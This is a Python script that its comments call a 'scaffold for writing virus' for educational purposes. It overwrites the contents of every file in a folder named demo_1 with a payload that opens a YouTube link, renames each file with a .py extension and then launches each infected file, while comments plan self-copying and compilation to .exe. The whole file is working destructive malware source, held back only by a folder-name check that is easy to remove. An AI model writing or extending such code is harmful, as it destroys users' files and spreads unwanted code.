#!/usr/bin/env python3
import os, sys, subprocess, time

# reference: https://www.geeksforgeeks.org/python/viruses-from-newbie-to-pro/ 
# reference: https://dev.to/kaishira/computer-viruses-in-practice-self-replication-e10 -> idea for changing file extension & contents
# usage: scaffold for writing virus

# insertion phase: search for files to infect in a specific folder. Limit to files. 
# for educational purposes. place in folder marked for DEMO_1, corrupt & replicate. 
code="""#!usr/bin/env python3
import os, sys, webbrowser
url='https://www.youtube.com/watch?v=dQw4w9WgXcQ&list=RDdQw4w9WgXcQ&start_radio=1'
webbrowser.open(url, new=1, autoraise=True)"""
infectedFiles = []
def findFiles(path):
    
    if os.path.basename(path) != 'demo_1':
        print(os.path.basename(path))
        sys.exit("Use the demo folder: demo_1")
    allFiles = os.listdir(path)
    for file in allFiles: 
        if file in infectedFiles:
            continue
        # name = os.path.abspath(file)
        name = os.path.join(path, file)
        name_new = os.path.join(path, f'{file}.py')
        # change extension (add .exe at end)
        # overwrite contents 
        with open(name, 'w', encoding='utf-8') as f:
            f.write(code)
        try:
            os.rename(name, name_new)
        except(FileExistsError):
            os.remove(name_new)
            os.rename(name, name_new)
        # run the file 
        infectedFiles.append(name_new)
        # subprocess -> compile the file into a .exe file 
        # make a copy of itself 
    return 

# reference: https://stackoverflow.com/questions/60937345/how-to-set-up-relative-paths-to-make-a-portable-exe-build-in-pyinstaller-with-p
# reference: https://pyinstaller.org/en/stable/runtime-information.html
# usage: change path based on if compiled or script 

def resolve_path():
    if getattr(sys, 'frozen', False):
        new_path = os.path.abspath(os.path.dirname(sys.executable))
    else: 
        new_path = os.path.abspath(__file__)
        new_path = os.path.dirname(new_path)
    return new_path

path = resolve_path()
path = os.path.join(path, 'demo_1')
findFiles(path)
# execution phase: do something
for f in infectedFiles:
    subprocess.Popen(['python3', f])
    time.sleep(5)

